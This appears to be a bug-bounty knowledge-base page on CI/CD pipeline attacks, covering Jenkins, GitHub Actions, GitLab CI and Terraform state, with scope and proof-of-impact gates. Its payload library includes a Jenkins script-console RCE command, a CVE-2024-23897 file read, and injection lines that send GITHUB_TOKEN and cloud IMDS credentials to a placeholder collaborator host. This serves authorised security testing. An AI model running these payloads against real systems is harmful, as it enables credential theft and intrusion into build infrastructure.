# CI/CD Pipeline Security (GitHub Actions / Jenkins / GitLab CI) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting. CI/CD findings are over-reported because dashboards
> *look* exploitable — the "it-didn't-happen-without-proof" gate below is mandatory.

## Attacker Model / Fingerprinting

- **Jenkins**: `/login` HTML contains "Jenkins"; `/api/xml` returns `<hudson>`; header
  `X-Jenkins: <version>`; `/script/` returns "Groovy Script" console title.
- **GitHub Actions**: public org/repo with `.github/workflows/*.yml`; look for trigger types
  `pull_request_target`, `workflow_run`, `workflow_dispatch`.
- **GitLab CI**: `.gitlab-ci.yml` at repo root; `/admin/runners` (authenticated), runner
  registration tokens in config.toml/leaked logs.
- **Terraform state**: predictable bucket-naming patterns (`<org>.s3.amazonaws.com/
  terraform.tfstate`, `<org>-tfstate`, GCS/Azure Blob equivalents).

## "It-Didn't-Happen-Without-Proof" Gate (read before testing)

1. A login page or 403 on `/script` is NOT an unauthenticated script console — only an actual
   `scriptText` POST that returns your command's output counts.
2. A `pull_request_target` workflow is not automatically injectable — confirm untrusted data
   actually reaches an execution sink before opening any PR.
3. Blind injection requires OOB confirmation (Collaborator/interactsh, unique per sink) per
   AGENTS.md §12 — a workflow that "ran green" is not proof of code execution.
4. A `.tfstate` HTTP 200 is not credential exposure until parsed — many contain only resource
   IDs/ARNs/tags, no secrets.
5. Scope check first: most bug-bounty programs scope public repos only; self-hosted-runner
   attacks require opening a real PR — confirm the program allows this before acting.

## Testing Checklist

1. **Jenkins fingerprint + script console.** Check `X-Jenkins`/`X-Hudson` headers, then probe
   `/script`, `/scriptText`, `/jenkins/script`, `/ci/script` for status codes. 200 body from a
   `scriptText` POST with `println "id".execute().text` returning `uid=...(jenkins)` = confirmed
   RCE; a login/SSO page = not a finding.
2. **Jenkins CVE-2024-23897** (CLI arg-file expansion, ≤2.441/LTS≤2.426.2): pre-auth `@/etc/
   /passwd`-style file read via `jenkins-cli.jar`; if content comes back, escalate to reading
   `secret.key` + `secrets/master.key` + `credentials.xml` to decrypt stored credentials, or a
   user's `config.xml` API token.
3. **GitHub Actions — enumerate dangerous triggers.** Grep every `.github/workflows/*.yml`
   (including reusable/called workflows) for `pull_request_target` or `workflow_run` COMBINED
   with `${{ github.event.* }}`, `self-hosted`, `head.ref`/`head.sha` in the same job. Use
   `zizmor` or `actionlint` for the static pass before manual review.
4. **Distinguish the two injection sink classes** (critical — most false PoCs die here):
   - `${{ }}` template expansion into a shell `run:` block — substituted BEFORE the shell runs,
     so a backtick/`$(...)`/newline in the untrusted field becomes literal shell.
   - Reading an env var inside the shell (`GITHUB_TOKEN`, `secrets.X`) — these are shell
     variables; exfiltrate with `printenv`/`echo`, never `cat $VAR` (that opens a file named by
     the token's value and prints nothing).
5. **Poisoned-checkout path (no `${{ }}` needed).** If `pull_request_target` checks out the PR
   head and then runs a build step (`npm ci`, `make`, any `.github/` action in the PR tree), the
   runner executes attacker code directly via a build hook (`package.json` `preinstall`,
   Makefile target) — no template injection required at all.
6. **Self-hosted runner poisoning.** `runs-on: self-hosted` (or custom label) + public repo +
   `pull_request`/`pull_request_target` trigger = a fork PR's job runs on the org's own
   (possibly non-ephemeral) host. Confirm via `whoami; hostname; id` and an IMDS probe
   exfiltrated to a Collaborator domain — persistence and secret theft are the chain.
7. **OIDC trust-policy abuse.** Find `id-token: write` + `configure-aws-credentials`/
   `google-github-actions`/`azure/login` usage, then inspect the cloud-side trust policy for a
   missing or wildcarded `sub` condition (`repo:ORG/*:*` instead of a pinned branch/repo). Prove
   impact with `aws sts get-caller-identity` from a workflow you control, not just a
   permissive-looking policy.
8. **Actions cache poisoning.** The Actions cache is not branch-isolated by default — a fork/
   attacker-branch workflow can write a cache entry a later privileged default-branch workflow
   restores via a shared `restore-keys` prefix, injecting attacker files into a trusted build.
9. **Secrets in logs/artifacts.** Pull recent public-repo run logs
   (`gh api repos/ORG/REPO/actions/runs/<id>/logs`) and grep for leaked-credential patterns
   (`AKIA[0-9A-Z]{16}`, `ghp_[A-Za-z0-9]{36}`, `-----BEGIN`, JWT-shaped strings) printed before
   `::add-mask::` took effect — the masker only hides exact known values, derived/base64 forms
   slip through. Check `actions/upload-artifact` outputs too — artifacts are NOT secret-redacted.
10. **GitLab CI equivalent.** `.gitlab-ci.yml` review for unmasked variables, `CI_JOB_TOKEN`
    over-permission, and `rules:` that run privileged jobs on MRs from forks (GitLab's analogue
    of `pull_request_target`). A runner-registration token alone isn't a finding unless you can
    demonstrate it registers a runner that executes a target project's pipeline.
11. **Terraform state leakage.** Probe common public-bucket naming patterns, then `jq`-filter
    for live `password|secret|private_key|token|access_key` fields — not just resource IDs —
    and prove impact with a read-only credential check.
12. **Build image/artifact analysis.** `docker history --no-trunc <image>` to catch secrets
    removed in a later layer but still present in history; `trufflehog docker --only-verified`
    to filter to credentials that actually authenticate.
13. **Unpinned actions / dependency confusion.** `uses: owner/action@main` (tag, not SHA) is a
    supply-chain risk if the action maintainer's account could be compromised. Separately, check
    `package.json`/`requirements.txt` for internal package names not present on the public
    registry — publishing a higher-versioned public package with the same name can get it
    installed by the build instead.

## Technique / Payload Library

```bash
# Jenkins anon script console confirm
curl -s -X POST "https://$TARGET/scriptText" --data-urlencode 'script=println "id".execute().text'

# Jenkins CVE-2024-23897 pre-auth file read
java -jar jenkins-cli.jar -s "https://$TARGET/" -http connect-node "@/etc/passwd"

# GitHub Actions ${{ }} sink — PR title payload (exfil via printenv, never cat)
#   a"; printenv GITHUB_TOKEN | base64 | tr -d '\n' | { read T; curl "https://x.<COLLAB>/?t=$T"; }; echo "

# Self-hosted runner recon from inside a poisoned job
whoami; hostname; id
curl -s "https://x.<COLLAB>/?h=$(hostname)&u=$(whoami)"
curl -s "https://x.<COLLAB>/imds=$(curl -s --max-time 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ | base64 -w0)"

# Terraform state live-credential filter
jq -r '.resources[].instances[].attributes | to_entries[]
       | select(.key|test("password|secret|private_key|token|access_key";"i"))
       | "\(.key) = \(.value)"' terraform.tfstate
```

## Known CVEs (high-signal sample)

- CVE-2024-23897 — Jenkins CLI args4j `@`-file-expansion pre-auth arbitrary file read (≤2.441 /
  LTS ≤2.426.2) — escalates to RCE via `secret.key`+`credentials.xml` decryption.
- CVE-2018-1000861 — Jenkins Stapler dynamic routing reaches `groovy.lang.GroovyShell` — classic
  unauth script-execution chain on older Jenkins.
- CVE-2020-15228 — GitHub Actions `set-env`/`add-path` workflow-command injection from logged
  output (the vulnerability that drove deprecation of those commands in favor of `$GITHUB_ENV`).
- CVE-2016-3727 — Jenkins `/computer/(master)/api/xml` info disclosure for authenticated
  extended-read users (<2.3/LTS<1.651.2) — low severity but a quick version-gated check.

## Known False-Positive Patterns

- `/script` returning a login page (auth required) reported as "unauth RCE" — it is not; only
  an actual command-output response counts.
- `pull_request_target` present but untrusted input never reaches a sink (used only in an `if:`
  on `github.actor`, or the trigger is `pull_request` not `_target`) — not injectable.
- `${{ }}` reference already wrapped in an `env:` block and referenced via shell `$VAR` (the
  documented safe pattern) — not injectable.
- `.tfstate` 200 containing only resource metadata (IDs/ARNs/tags), no live secret fields.
- A masked GitLab variable marked `protected`, exposed only to protected branches the attacker
  can't push to.
- Trufflehog "unverified" hits that are example/expired keys — always re-run with
  `--only-verified` before citing a credential as live.

## Evidence Requirements

- Jenkins console: the `scriptText` POST request + response showing real command output
  (`uid=...`), not a login/SSO redirect.
- CVE-2024-23897: response containing real file content (e.g. `root:x:0:0`) alongside the
  confirmed Jenkins version in range.
- Actions injection: the data-flow proof (sink location in the YAML) + either a readable
  response or an OOB Collaborator callback carrying the runner's source IP/exfiltrated value.
- OIDC abuse: `aws sts get-caller-identity` (or cloud equivalent) output showing the assumed
  privileged role ARN from a workflow you control.
- Terraform state: the extracted live-credential field + a read-only proof it authenticates.

## Related Writeups

- `writeups/processed/remote-code-execution-rce-rce-jenkins-instance*.md` — real-world
  unauthenticated/misconfigured Jenkins instance RCE, directly matches the Phase-1 script-console
  pattern above.

## Sources

- `skills2/skills2/hunt-cicd/SKILL.md` (primary — phased methodology, chain table, FP gate,
  validation discipline)
- `skills2/skills2/cicd-security/SKILL.md` (GitHub Actions-focused companion — quick-kill
  checklist, bug-class table, report template)
- `skills2/skills2/enriched-security-skills/jenkins/SKILL.md`
- `writeups/index.md` (keyword match: jenkins)
